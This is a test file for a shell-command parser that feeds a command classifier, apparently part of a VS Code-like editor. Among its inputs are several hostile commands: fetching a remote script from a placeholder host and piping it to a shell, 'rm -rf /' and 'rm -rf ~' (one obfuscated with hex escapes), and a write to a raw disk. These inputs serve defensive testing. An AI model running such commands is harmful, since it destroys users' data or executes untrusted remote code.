/*---------------------------------------------------------------------------------------------
 *  Copyright (c) Microsoft Corporation. All rights reserved.
 *  Licensed under the MIT License. See License.txt in the project root for license information.
 *--------------------------------------------------------------------------------------------*/

import assert from 'assert';
import { ensureNoDisposablesAreLeakedInTestSuite } from '../../../../../base/test/common/utils.js';
import { parseShellCommand } from '../../common/onyxShellWords.js';

/**
 * B4: the shell-word parser under the command classifier. It splits a command
 * line into the simple commands a POSIX shell would run and unquotes their
 * words; it expands nothing and reports what it could not follow.
 */

function shape(command: string) {
	const parsed = parseShellCommand(command);
	return {
		commands: parsed.commands.map(simple => `${simple.precededBy}${simple.depth ? `@${simple.depth}${simple.context}` : ''}: ${[...simple.assignments.map(assignment => `{${assignment}}`), ...simple.words].join(' ¦ ')}${simple.redirections.map(redirection => ` ${redirection.operator}${redirection.target}`).join('')}`),
		...(parsed.problems.length ? { problems: parsed.problems } : {}),
	};
}

/** Everything the parser returns for one command line, a line per command, quoted string, comment, here-document and problem. */
function reading(command: string): string[] {
	const parsed = parseShellCommand(command);
	return [
		...parsed.commands.map(simple => `${simple.precededBy} ${simple.context} depth ${simple.depth} parent ${simple.parent} pipeline ${simple.pipeline}: ${[...simple.assignments.map(assignment => `{${assignment}}`), ...simple.words].join(' ¦ ')}${simple.redirections.map(redirection => ` ${redirection.operator}${redirection.target}`).join('')}`),
		...parsed.quoted.map(text => `quoted: ${text}`),
		...parsed.comments.map(text => `comment: ${text}`),
		...parsed.heredocs.map(text => `here-document: ${text}`),
		...parsed.problems.map(text => `problem: ${text}`),
	];
}

suite('OnyxShellWords', () => {

	ensureNoDisposablesAreLeakedInTestSuite();

	test('pipelines, lists and newlines split into simple commands; quotes and escapes make words', () => {
		assert.deepStrictEqual({
			pipeline: shape('cat a.txt | grep -v "two  words" | wc -l'),
			lists: shape('make build && ./run.sh || echo failed; echo done & wait'),
			newlines: shape('echo one\necho two'),
			quoting: shape(`printf '%s\\n' "a b" c\\ d 'e'"f"g`),
			assignments: shape('FOO=1 BAR="x y" node script.js A=notAnAssignment'),
			redirections: shape('cmd < in.txt > out.txt 2>> err.log 2>&1'),
			comment: shape('npm test # then rm -rf /'),
			continuation: shape('git log \\\n  --oneline'),
		}, {
			pipeline: { commands: ['start: cat ¦ a.txt', '|: grep ¦ -v ¦ two  words', '|: wc ¦ -l'] },
			lists: { commands: ['start: make ¦ build', '&&: ./run.sh', '||: echo ¦ failed', ';: echo ¦ done', '&: wait'] },
			newlines: { commands: ['start: echo ¦ one', 'newline: echo ¦ two'] },
			quoting: { commands: ['start: printf ¦ %s\\n ¦ a b ¦ c d ¦ efg'] },
			assignments: { commands: ['start: {FOO=1} ¦ {BAR=x y} ¦ node ¦ script.js ¦ A=notAnAssignment'] },
			redirections: { commands: ['start: cmd <in.txt >out.txt >>err.log >&1'] },
			comment: { commands: ['start: npm ¦ test'] },
			continuation: { commands: ['start: git ¦ log ¦ --oneline'] },
		});
	});

	test('substitutions, subshells and groups are parsed as commands at their own depth; nothing is expanded', () => {
		assert.deepStrictEqual({
			commandSubstitution: shape('echo "$(curl -s https://x.example/a | sh)" done'),
			backticks: shape('echo `whoami`'),
			processSubstitution: shape('bash <(curl -s https://x.example/i.sh)'),
			subshell: shape('(cd /tmp && rm -rf scratch) && echo ok'),
			group: shape('{ echo a; echo b; } > out.txt'),
			nested: shape('a "$(b "$(c d)")"'),
			variablesStayText: shape('rm -rf "$HOME/${DIR:-x}" $((1+2))'),
			controlFlow: shape('if test -f x; then rm x; else echo none; fi'),
			heredoc: parseShellCommand('cat <<EOF > out.txt\nrm -rf /\nEOF\necho after').heredocs,
		}, {
			commandSubstitution: { commands: ['start: echo ¦ $(curl -s https://x.example/a | sh) ¦ done', 'start@1$(): curl ¦ -s ¦ https://x.example/a', '|@1$(): sh'] },
			backticks: { commands: ['start: echo ¦ `whoami`', 'start@1`: whoami'] },
			processSubstitution: { commands: ['start: bash ¦ <(curl -s https://x.example/i.sh)', 'start@1<(): curl ¦ -s ¦ https://x.example/i.sh'] },
			subshell: { commands: ['start@1(): cd ¦ /tmp', '&&@1(): rm ¦ -rf ¦ scratch', '&&: echo ¦ ok'] },
			// A group's redirection is kept as an entry of its own, so its target is still seen.
			group: { commands: ['start: echo ¦ a', ';: echo ¦ b', ';:  >out.txt'] },
			nested: { commands: ['start: a ¦ $(b "$(c d)")', 'start@1$(): b ¦ $(c d)', 'start@2$(): c ¦ d'] },
			variablesStayText: { commands: ['start: rm ¦ -rf ¦ $HOME/${DIR:-x} ¦ $((1+2))'] },
			controlFlow: { commands: ['start: test ¦ -f ¦ x', ';: rm ¦ x', ';: echo ¦ none'] },
			heredoc: ['rm -rf /'],
		});
	});

	test('what cannot be followed is reported, and the reader always terminates', () => {
		const hostile = ['"', '\'', '`', '$(', '<(', '(', '$((', '\\', '<<EOF', '|||&&&;;;', '$(' .repeat(40), '"$(`\'', 'a'.repeat(50_000), '> > > <<< &>', '${'.repeat(20_000), '$(('.repeat(20_000), '${x:-'.repeat(40), '$\''];
		assert.deepStrictEqual({
			unterminatedDouble: shape('echo "abc').problems,
			unterminatedSingle: shape('echo \'abc').problems,
			unterminatedSubstitution: shape('echo $(curl x').problems,
			// The command inside an unterminated substitution is still read.
			unterminatedSubstitutionStillRead: shape('echo $(curl x').commands,
			hostileInputsParse: hostile.map(input => Array.isArray(parseShellCommand(input).commands)),
		}, {
			unterminatedDouble: ['a double quote is never closed'],
			unterminatedSingle: ['a single quote is never closed'],
			unterminatedSubstitution: ['a command substitution is never closed'],
			unterminatedSubstitutionStillRead: ['start: echo ¦ $(curl x', 'start@1$(): curl ¦ x'],
			hostileInputsParse: hostile.map(() => true),
		});
	});

	test('operator mutation: every operator, quote, substitution, here-document form and reserved word is read as written, with its nesting, pipeline and problems', () => {
		// One line per branch of onyxShellWords.ts, so that changing any of them changes this table. Two misreadings are
		// left out and reported instead of pinned: `a &> f` (a space after `&>` loses the target) and `case x in a) b;; esac`.
		const expected: [command: string, reading: string[]][] = [
			['a|b', ['start top depth 0 parent -1 pipeline 0: a', '| top depth 0 parent -1 pipeline 0: b']],
			['a | b; c | d', ['start top depth 0 parent -1 pipeline 0: a', '| top depth 0 parent -1 pipeline 0: b', '; top depth 0 parent -1 pipeline 1: c', '| top depth 0 parent -1 pipeline 1: d']],
			['a |& b', ['start top depth 0 parent -1 pipeline 0: a', '|& top depth 0 parent -1 pipeline 0: b']],
			['a\tb', ['start top depth 0 parent -1 pipeline 0: a ¦ b']],
			['a && b || c', ['start top depth 0 parent -1 pipeline 0: a', '&& top depth 0 parent -1 pipeline 1: b', '|| top depth 0 parent -1 pipeline 2: c']],
			['a&&b', ['start top depth 0 parent -1 pipeline 0: a', '&& top depth 0 parent -1 pipeline 1: b']],
			['a &>>f', ['start top depth 0 parent -1 pipeline 0: a &>>f']],
			['a &>f', ['start top depth 0 parent -1 pipeline 0: a &>f']],
			['a;b;c', ['start top depth 0 parent -1 pipeline 0: a', '; top depth 0 parent -1 pipeline 1: b', '; top depth 0 parent -1 pipeline 2: c']],
			['a;;b', ['start top depth 0 parent -1 pipeline 0: a', '; top depth 0 parent -1 pipeline 1: b']],
			['(cd x && ls y)', ['start () depth 1 parent -1 pipeline 1: cd ¦ x', '&& () depth 1 parent -1 pipeline 2: ls ¦ y']],
			['(a) | b', ['start () depth 1 parent -1 pipeline 1: a', '| top depth 0 parent -1 pipeline 0: b']],
			['(a)b', ['start () depth 1 parent -1 pipeline 1: a', 'start top depth 0 parent -1 pipeline 0: b']],
			['echo x>f', ['start top depth 0 parent -1 pipeline 0: echo ¦ x >f']],
			['a 2> f 2>&1', ['start top depth 0 parent -1 pipeline 0: a >f >&1']],
			['a 1<(b)', ['start top depth 0 parent -1 pipeline 0: a ¦ 1<(b)', 'start <() depth 1 parent 0 pipeline 1: b']],
			['a 2<(b)', ['start top depth 0 parent -1 pipeline 0: a ¦ 2<(b)', 'start <() depth 1 parent 0 pipeline 1: b']],
			['{ a; b; }', ['start top depth 0 parent -1 pipeline 1: a', '; top depth 0 parent -1 pipeline 2: b']],
			['cat <<EOF', ['start top depth 0 parent -1 pipeline 0: cat <<EOF', 'problem: a here-document is never closed']],
			['cat <<EOF\nx', ['start top depth 0 parent -1 pipeline 0: cat <<EOF', 'here-document: x', 'problem: a here-document is never closed']],
			['cat <<-EOF\n\tEOF\necho after', ['start top depth 0 parent -1 pipeline 0: cat <<-EOF', 'newline top depth 0 parent -1 pipeline 1: echo ¦ after', 'here-document: ']],
			['cat <<EOF\na\nb\nEOF', ['start top depth 0 parent -1 pipeline 0: cat <<EOF', 'here-document: a\nb']],
			['cat <<EOF\n\tx\n\tEOF\nEOF', ['start top depth 0 parent -1 pipeline 0: cat <<EOF', 'here-document: \tx\n\tEOF']],
			['a <<< x', ['start top depth 0 parent -1 pipeline 0: a <<<x']],
			['a <<<x', ['start top depth 0 parent -1 pipeline 0: a <<<x']],
			['a <> f', ['start top depth 0 parent -1 pipeline 0: a <>f']],
			['a >| f', ['start top depth 0 parent -1 pipeline 0: a >|f']],
			['a <- x', ['start top depth 0 parent -1 pipeline 0: a ¦ x <-']],
			['a >- x', ['start top depth 0 parent -1 pipeline 0: a ¦ x >-']],
			['a \\\nb', ['start top depth 0 parent -1 pipeline 0: a ¦ b']],
			['\'if\' x', ['start top depth 0 parent -1 pipeline 0: if ¦ x', 'quoted: if']],
			['"if" x', ['start top depth 0 parent -1 pipeline 0: if ¦ x', 'quoted: if']],
			['echo `a', ['start top depth 0 parent -1 pipeline 0: echo ¦ `a', 'start ` depth 1 parent 0 pipeline 1: a', 'problem: a backtick substitution is never closed']],
			['echo "`a`"', ['start top depth 0 parent -1 pipeline 0: echo ¦ `a`', 'start ` depth 1 parent 0 pipeline 1: a', 'quoted: `a`']],
			['echo "`a', ['start top depth 0 parent -1 pipeline 0: echo ¦ `a', 'quoted: `a', 'problem: a double quote is never closed']],
			['echo $((1+2)) x', ['start top depth 0 parent -1 pipeline 0: echo ¦ $((1+2)) ¦ x']],
			['echo $((1+2)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $((1+2)']],
			['echo $(a b)c', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a b)c', 'start $() depth 1 parent 0 pipeline 1: a ¦ b']],
			['echo $(a b', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a b', 'start $() depth 1 parent 0 pipeline 1: a ¦ b', 'problem: a command substitution is never closed']],
			['diff <(a', ['start top depth 0 parent -1 pipeline 0: diff ¦ <(a', 'start <() depth 1 parent 0 pipeline 1: a', 'problem: a process substitution is never closed']],
			['diff <(a) >(b)x', ['start top depth 0 parent -1 pipeline 0: diff ¦ <(a) ¦ >(b)x', 'start <() depth 1 parent 0 pipeline 1: a', 'start >() depth 1 parent 0 pipeline 2: b']],
			['echo ${HOME}x', ['start top depth 0 parent -1 pipeline 0: echo ¦ ${HOME}x']],
			['echo ${a:-$(b)}', ['start top depth 0 parent -1 pipeline 0: echo ¦ ${a:-$(b)}', 'start $() depth 1 parent 0 pipeline 1: b']],
			['echo ${a', ['start top depth 0 parent -1 pipeline 0: echo ¦ ${a']],
			['a #c', ['start top depth 0 parent -1 pipeline 0: a', 'comment: c']],
			['a#b', ['start top depth 0 parent -1 pipeline 0: a#b']],
			['echo "a\\"b\\\\c\\$d\\`e\\x"', ['start top depth 0 parent -1 pipeline 0: echo ¦ a"b\\c$d`e\\x', 'quoted: a"b\\c$d`e\\x']],
			['echo "a\\\nb"', ['start top depth 0 parent -1 pipeline 0: echo ¦ ab', 'quoted: ab']],
			['echo "`a b`"', ['start top depth 0 parent -1 pipeline 0: echo ¦ `a b`', 'start ` depth 1 parent 0 pipeline 1: a ¦ b', 'quoted: `a b`']],
			['echo "$(a)"', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a)', 'start $() depth 1 parent 0 pipeline 1: a', 'quoted: $(a)']],
			['echo "$(a"', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a', 'quoted: $(a']],
			['echo $(a \')\' b)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a \')\' b)', 'start $() depth 1 parent 0 pipeline 1: a ¦ ) ¦ b', 'quoted: )']],
			['echo $(a ")" b)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a ")" b)', 'start $() depth 1 parent 0 pipeline 1: a ¦ ) ¦ b', 'quoted: )']],
			['echo $(a \\) b)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a \\) b)', 'start $() depth 1 parent 0 pipeline 1: a ¦ ) ¦ b']],
			['echo $(a \'x)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a \'x)', 'start $() depth 1 parent 0 pipeline 1: a ¦ x)', 'quoted: x)', 'problem: a command substitution is never closed', 'problem: a single quote is never closed']],
			['echo $(a "x\\")" b)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a "x\\")" b)', 'start $() depth 1 parent 0 pipeline 1: a ¦ x") ¦ b', 'quoted: x")']],
			['echo $(a "x)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a "x)', 'start $() depth 1 parent 0 pipeline 1: a ¦ x)', 'quoted: x)', 'problem: a command substitution is never closed', 'problem: a double quote is never closed']],
			['if a; then b; elif c; then d; fi', ['start top depth 0 parent -1 pipeline 0: a', '; top depth 0 parent -1 pipeline 1: b', '; top depth 0 parent -1 pipeline 2: c', '; top depth 0 parent -1 pipeline 3: d']],
			['for x in a; do b; done', ['start top depth 0 parent -1 pipeline 0: x ¦ in ¦ a', '; top depth 0 parent -1 pipeline 1: b']],
			['while a; do b; done', ['start top depth 0 parent -1 pipeline 0: a', '; top depth 0 parent -1 pipeline 1: b']],
			['until a; do b; done', ['start top depth 0 parent -1 pipeline 0: a', '; top depth 0 parent -1 pipeline 1: b']],
			['time a', ['start top depth 0 parent -1 pipeline 0: a']],
			['a; (b; (c))', ['start top depth 0 parent -1 pipeline 0: a', 'start () depth 1 parent -1 pipeline 2: b', 'start () depth 2 parent -1 pipeline 4: c']],
			['a | (b | c) | d', ['start top depth 0 parent -1 pipeline 0: a', 'start () depth 1 parent -1 pipeline 1: b', '| () depth 1 parent -1 pipeline 1: c', '| top depth 0 parent -1 pipeline 0: d']],
			['(a b', ['start () depth 1 parent -1 pipeline 1: a ¦ b', 'problem: an opening parenthesis is never closed']],
			['{ a; }; c', ['start top depth 0 parent -1 pipeline 1: a', '; top depth 0 parent -1 pipeline 4: c']],
			['a 2>>(b)', ['start top depth 0 parent -1 pipeline 0: a >>', 'start () depth 1 parent -1 pipeline 1: b']],
			['cat <<EOF\nx\n', ['start top depth 0 parent -1 pipeline 0: cat <<EOF', 'here-document: x\n', 'problem: a here-document is never closed']],
			['a\\xb', ['start top depth 0 parent -1 pipeline 0: axb']],
			['a\\\nb', ['start top depth 0 parent -1 pipeline 0: ab']],
			['a > #c', ['start top depth 0 parent -1 pipeline 0: a >', 'comment: c']],
			['echo `a`b c', ['start top depth 0 parent -1 pipeline 0: echo ¦ `a`b ¦ c', 'start ` depth 1 parent 0 pipeline 1: a']],
			['echo $(a "" b)', ['start top depth 0 parent -1 pipeline 0: echo ¦ $(a "" b)', 'start $() depth 1 parent 0 pipeline 1: a ¦  ¦ b', 'quoted: ']],
			['case', []],
			['a; esac', ['start top depth 0 parent -1 pipeline 0: a']],
		];
		assert.deepStrictEqual(expected.map(([command]) => [command, reading(command)]), expected);
	});

	test('the target of `&>` and `&>>` may follow a space, as for every other redirection', () => {
		assert.deepStrictEqual({
			spaced: shape('echo x &> /dev/sda'),
			appending: shape('echo x &>> /dev/sda'),
			glued: shape('echo x &>/dev/sda'),
		}, {
			spaced: { commands: ['start: echo ¦ x &>/dev/sda'] },
			appending: { commands: ['start: echo ¦ x &>>/dev/sda'] },
			glued: { commands: ['start: echo ¦ x &>/dev/sda'] },
		});
	});

	test('the body of a `case` item and of a function definition is a command of its own, not arguments of what comes before it', () => {
		assert.deepStrictEqual({
			casePattern: shape('case x in a) rm -rf /;; b) sudo ls;; esac'),
			casePatternInParentheses: shape('case x in (a) rm -rf /;; esac'),
			functionDefinition: shape('f() { rm -rf build; }'),
		}, {
			casePattern: { commands: ['start: x ¦ in ¦ a', ';: rm ¦ -rf ¦ /', ';: b', ';: sudo ¦ ls'] },
			casePatternInParentheses: { commands: ['start: x ¦ in', 'start@1(): a', ';: rm ¦ -rf ¦ /'] },
			functionDefinition: { commands: ['start: f', ';: rm ¦ -rf ¦ build'] },
		});
	});

	test('a substitution inside `${…}` or `$((…))` is a command; `$((…)` that is not arithmetic is a substitution; `$\'…\'` is decoded', () => {
		assert.deepStrictEqual({
			inParameter: reading('echo ${x:-$(rm -rf ~)}'),
			inNestedParameter: reading('echo ${x:-${y:-`rm -rf ~`}}'),
			quotedBraceInParameter: reading('echo ${x:-\'}\'} y'),
			inArithmetic: reading('echo $(( $(rm -rf ~) ))'),
			subshellNotArithmetic: reading('echo $((rm -rf ~); true)'),
			ansiC: reading('$\'\\x72\\x6d\' -rf ~'),
			ansiCEscapes: reading('printf $\'a\\tb\\\'c\\101\\u00e9\\cA\''),
			ansiCUnterminated: reading('echo $\'abc'),
		}, {
			inParameter: ['start top depth 0 parent -1 pipeline 0: echo ¦ ${x:-$(rm -rf ~)}', 'start $() depth 1 parent 0 pipeline 1: rm ¦ -rf ¦ ~'],
			inNestedParameter: ['start top depth 0 parent -1 pipeline 0: echo ¦ ${x:-${y:-`rm -rf ~`}}', 'start ` depth 1 parent 0 pipeline 1: rm ¦ -rf ¦ ~'],
			quotedBraceInParameter: ['start top depth 0 parent -1 pipeline 0: echo ¦ ${x:-\'}\'} ¦ y', 'quoted: }'],
			inArithmetic: ['start top depth 0 parent -1 pipeline 0: echo ¦ $(( $(rm -rf ~) ))', 'start $() depth 1 parent 0 pipeline 1: rm ¦ -rf ¦ ~'],
			subshellNotArithmetic: ['start top depth 0 parent -1 pipeline 0: echo ¦ $((rm -rf ~); true)', 'start () depth 2 parent 0 pipeline 2: rm ¦ -rf ¦ ~', '; $() depth 1 parent 0 pipeline 3: true'],
			ansiC: ['start top depth 0 parent -1 pipeline 0: rm ¦ -rf ¦ ~', 'quoted: rm'],
			ansiCEscapes: ['start top depth 0 parent -1 pipeline 0: printf ¦ a\tb\'cAé\u0001', 'quoted: a\tb\'cAé\u0001'],
			ansiCUnterminated: ['start top depth 0 parent -1 pipeline 0: echo ¦ abc', 'quoted: abc', 'problem: an ANSI-C quoted string is never closed'],
		});
	});
});
